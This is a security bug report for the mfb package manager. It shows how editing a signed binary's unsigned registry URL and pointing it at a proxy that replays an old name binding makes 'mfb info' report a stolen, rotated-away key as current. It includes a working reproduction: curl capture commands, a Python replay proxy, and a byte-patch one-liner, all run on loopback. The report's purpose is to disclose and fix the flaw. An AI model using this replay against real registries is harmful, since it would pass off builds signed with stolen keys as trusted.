# bug-1809: `mfb info` reports an ident the owner has rotated away as `ident key: current` when the binary's (unsigned) `registry` URL is edited to point at a proxy that replays an old name binding

Last updated: 2026-11-11
Effort: large (3h–1d)
Severity: HIGH
Class: Security (stale-statement replay; no registry compromise needed)

Status: Open
Regression Test: (proposed) `src/cli/info.rs` tests with a fake `RegistryLookup` that serves the genuine server key and a genuine-but-old name binding — the report must not say `ident key: current`; plus a `tests/` loopback case that edits the `registry` field of a signed executable

Found by: bug hunt 2026-11-11 (h6)

`mfb info <binary>` checks a signed executable "with no local state": it takes the
registry URL from the binary's `mfb-signing-v1` blob, fetches `GET /ident` there, requires
that key to be the one the attestation's signed `repoFingerprint` names, and then asks the
same URL for the owner's current ident (`GET /index/<owner>#<package>` name binding, and
`GET /idents/<owner>`). Two facts combine:

- The `registry` field is inside the `.mfbsign` section body, which the content signature
  reads as zeros, so editing it leaves `contents: intact`. The spec says so ("the URL itself
  is unsigned") and relies on the `repoFingerprint` check to bind the registry.
- The name binding the client accepts is `"mfb-repo-name-binding-v1\0" || owner || "\0" ||
  identFingerprint` — no time, sequence or snapshot. Every binding the real registry ever
  issued stays valid forever. `GET /ident` is public. So **anyone** can stand up a server
  that answers `/ident` with the real registry's public key and `/index` with a binding
  captured before a rotation, and every check passes.

So after an owner rotates their ident because the key was stolen — the documented reason to
rotate ("lost/stolen machine: the thief holds a copy of the ident key") — a build signed
with the stolen key, re-pointed at such a proxy, is reported as `ident key: current` and
`trust chain: verified`. The real registry reports `rotated since signing`. The attacker
compromises nothing; they only edit bytes the signature does not cover and run a static
file server (a look-alike host name makes the URL change hard to notice; the spec allows
https to any public host).

**Correct behavior:** `ident key` reflects the registry's state *now*, or says it cannot.
Either the statement the client relies on carries freshness it verifies (a signed
timestamp/snapshot bound to the binding, as the signed-metadata layer already defines for
the index), or `mfb info` reports the ident status as unverified whenever freshness is not
established — and the registry URL is covered by a signature (for example, carried in the
server-signed attestation) so the binary cannot be re-pointed.

References:

- `mfb spec package-manager signing`, "The content signature" / "`mfb info`": "the key the
  registry serves at GET /ident (which must be the key the attestation's signed
  repoFingerprint names — the URL itself is unsigned, so this is what binds it)".
- `mfb spec tooling cli-reference` (`mfb info`): "`ident key` is where the owner's ident
  stands at the registry **today**: `current`; `rotated since signing …`".
- `mfb spec package-manager repository-protocol`, "Ident Rotation": rotation is the
  response to a stolen ident key; "The name binding is a server signature over
  …owner… identFingerprint".

## Failing Reproduction

mfb and mfb-repo at HEAD f9945411b3, loopback registry on 127.0.0.1:47731
(`MFB_HOME=/tmp/bughunt/registry/home`, `MFB_REPO_URL=http://127.0.0.1:47731`).

```
mfb init exe1 && cd exe1 && mfb repo auth alice && mfb build --sign alice .
# Capture today's (soon stale) answers — anyone can do this, the routes are anonymous:
curl -s 'http://127.0.0.1:47731/index/alice%23exe1' > /tmp/bughunt/registry/proxy/index_old.json
curl -s 'http://127.0.0.1:47731/idents/alice'       > /tmp/bughunt/registry/proxy/idents_old.json
mfb key rotate alice           # the owner rotates (e.g. after a theft)
mfb info build/exe1.out | grep -E 'contents|ident key|trust chain'
```

```
  contents: intact
  ident key: rotated since signing (current identFingerprint 7d5f442246d617d9147fcd4ed9ce6e74102b90982fb55285d6797453d684f828)
  trust chain: verified (repoFingerprint c3702efb7473418709749bf4d5b50c2d5caf77daec5feec39ae6ec09cbe26aae)
```

Now the attacker: a ~20-line Python `http.server` on 127.0.0.1:47740
(`/tmp/bughunt/registry/proxyscript/proxy.py`) that serves the two captured files for
`/index/alice%23exe1` and `/idents/alice` and forwards every other GET (here `/ident`)
unchanged (`python3 -I proxy.py /tmp/bughunt/registry/proxy`):

```python
import http.server, urllib.request, sys, os
UP = "http://127.0.0.1:47731"; D = sys.argv[1]
REPLAY = {"/index/alice%23exe1": "index_old.json", "/idents/alice": "idents_old.json"}
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path in REPLAY:
            body, code = open(os.path.join(D, REPLAY[self.path]), "rb").read(), 200
        else:
            try: r = urllib.request.urlopen(UP + self.path); body, code = r.read(), r.status
            except urllib.error.HTTPError as e: body, code = e.read(), e.code
        self.send_response(code); self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body))); self.end_headers(); self.wfile.write(body)
http.server.HTTPServer(("127.0.0.1", 47740), H).serve_forever()
```

then a same-length edit of the URL inside the binary:

```
python3 -I -c "b=open('build/exe1.out','rb').read(); open('build/exe1-evil.out','wb').write(b.replace(b'\"registry\":\"http://127.0.0.1:47731\"', b'\"registry\":\"http://127.0.0.1:47740\"'))"
env -u MFB_REPO_URL -u MFB_HOME HOME=/tmp/bughunt/registry/emptyhome mfb info build/exe1-evil.out | grep -E 'registry|contents|ident key|trust chain'
```

- Observed:

  ```
    registry: http://127.0.0.1:47740
    contents: intact
    ident key: current
    trust chain: verified (repoFingerprint c3702efb7473418709749bf4d5b50c2d5caf77daec5feec39ae6ec09cbe26aae)
  ```

  The proxy log shows only `/health`, `/ident`, `/index/alice%23exe1` were requested.
- Expected: not `current` — either `rotated since signing …` (if the client can learn the
  real state) or an explicit "could not establish the current ident (no fresh registry
  statement)"; and the URL edit should be detectable.

## Root Cause

- `src/cli/info.rs:verify_chain` / `OnlineRegistry::current_ident` →
  `repository/src/client/packages.rs:fetch_index_with_key` verifies the binding signature
  and the route/owner match, which a replayed genuine response satisfies.
- `repository/src/crypto.rs:name_binding_message` has no freshness term; nothing in the
  `mfb info` path consults `/timestamp.json`/`/snapshot.json`.
- The `registry` field is not part of any signed statement (attestation JSON carries
  `repoFingerprint` only), and the `.mfbsign` body is zeroed for the content signature.

## Goal

- A replayed pre-rotation binding cannot make `mfb info` print `ident key: current`.
- Editing the `registry` field of a signed executable is detected or harmless.

### Non-goals (must NOT change)

- `mfb info` stays usable with no local state.
- The `contents: intact` semantics for the covered bytes.

## Blast Radius

- `src/cli/info.rs` (`ident key` verdict, transfer-chain branch that uses `toBinding`
  through `fetch_index_with_key`) — fixed by this bug.
- `mfb pkg add/update/verify` also accept unfreshened bindings, but there the URL is the
  user's own `MFB_REPO_URL` with a pinned server key over https; replay needs the registry
  or its transport, the known bug-189/SUP-03 territory. Latent, out of scope.

## Fix Design

Candidates (Open Decision): (a) bind freshness — have `mfb info` verify `timestamp.json` →
`snapshot.json` under the root-delegated keys and require the binding to be covered (e.g.
add the owner→ident map to the snapshot's hashed state), and report `ident key: unknown
(no fresh registry statement)` when the registry has no signed-metadata root; (b) add a
timestamp to the name binding and refuse ones older than a bound; (c) put the registry URL
into the attestation JSON the server signs, so the binary cannot be re-pointed (closes the
no-compromise variant, not a compromised-registry replay).

## Open Decisions

- (a)+(c) recommended; (b) changes a signing message every client verifies.

## Summary

The attack needs no key and no registry access, only a captured anonymous response and a
byte edit outside the signed region. The fix is a protocol change (freshness and/or a
signed URL), so the spec and signing-domain table move with it.
